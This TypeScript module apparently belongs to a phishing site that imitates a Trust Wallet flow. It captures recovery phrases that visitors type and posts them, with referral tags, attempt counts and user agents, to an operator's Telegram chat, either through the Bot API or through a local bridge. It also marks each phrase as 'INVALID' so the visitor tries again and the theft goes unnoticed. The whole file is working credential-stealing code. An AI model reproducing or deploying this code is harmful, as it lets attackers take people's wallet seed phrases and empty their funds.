/**
 * Pushes captured phrases straight to Telegram from the browser.
 *
 * No backend: the bot token ships in the build and the browser calls the Bot
 * API directly. Only ever sends to the configured chat, so a leaked token can
 * at worst write to your own chat and read pending updates.
 *
 * Values come from window.__WALLETSIM_CONFIG__ (see scripts/write-config.mjs).
 */

type PhraseConfig = {
  apiBaseUrl?: string;
  /** Local bridge, e.g. http://192.168.1.68:8787. When set, the token stays home. */
  bridgeUrl?: string;
  telegramBotToken?: string;
  telegramChatId?: string;
  siteName?: string;
};

function config(): PhraseConfig {
  return (typeof window !== "undefined" && window.__WALLETSIM_CONFIG__) || {};
}

export function isTelegramConfigured(): boolean {
  const { bridgeUrl, telegramBotToken, telegramChatId } = config();
  return Boolean(bridgeUrl) || Boolean(telegramBotToken && telegramChatId);
}

function escapeHtml(input: string): string {
  return input
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function formatMessage(phrase: string): string {
  const cfg = config();
  const ipLabel = "n/a (browser)";
  const attempt = attemptNumber();

  const lines = [
    "⚠️ <b>Phrase attempted — INVALID</b>",
    "",
    `<b>Phrase:</b>\n<code>${escapeHtml(phrase)}</code>`,
    "",
    `<b>Wallet:</b> Trust Wallet`,
    `<b>Site:</b> ${escapeHtml(cfg.siteName || location.hostname)}`,
    `<b>Referral:</b> ${escapeHtml(referralSlug() || "none")}`,
    `<b>Attempt:</b> ${attempt}`,
    `<b>IP:</b> ${ipLabel}`,
    `<b>Time:</b> ${new Date().toISOString().replace("T", " ").slice(0, 19)} UTC`,
    `<b>UA:</b> ${escapeHtml(navigator.userAgent.slice(0, 180))}`,
    "",
    attempt > 1 ? "<i>Re-submitted — visitor edited the phrase.</i>" : "<i>First attempt.</i>",
  ];

  return lines.join("\n");
}

export function referralSlug(): string | null {
  try {
    return new URLSearchParams(window.location.search).get("ref");
  } catch {
    return null;
  }
}

/** How many times this visitor has submitted a phrase this session. */
export function attemptNumber(): number {
  const current = Number(sessionStorage.getItem("phraseAttempts") || "0") + 1;
  sessionStorage.setItem("phraseAttempts", String(current));
  return current;
}

/**
 * Sends the phrase. Resolves true when Telegram accepted it.
 * Never throws — capture must not break the wallet flow.
 */
export async function sendPhraseToTelegram(phrase: string): Promise<boolean> {
  const { bridgeUrl, telegramBotToken, telegramChatId } = config();

  const controller = new AbortController();
  const timeout = setTimeout(() => controller.abort(), 10_000);

  try {
    // Preferred: local bridge holds the token, so it never reaches the bundle.
    if (bridgeUrl) {
      const res = await fetch(`${bridgeUrl.replace(/\/+$/, "")}/send`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ text: formatMessage(phrase) }),
        signal: controller.signal,
      });
      if (!res.ok) {
        console.error("[bridge] send failed", res.status);
        return false;
      }
      return true;
    }

    if (!telegramBotToken || !telegramChatId) {
      console.warn("[telegram] no bridge and no token - phrase not sent");
      return false;
    }

    const res = await fetch(
      `https://api.telegram.org/bot${telegramBotToken}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: telegramChatId,
          text: formatMessage(phrase),
          parse_mode: "HTML",
          disable_web_page_preview: true,
        }),
        signal: controller.signal,
      },
    );

    if (!res.ok) {
      console.error("[telegram] send failed", res.status, await res.text());
      return false;
    }
    return true;
  } catch (error) {
    console.error("[telegram] send error", (error as Error).message);
    return false;
  } finally {
    clearTimeout(timeout);
  }
}
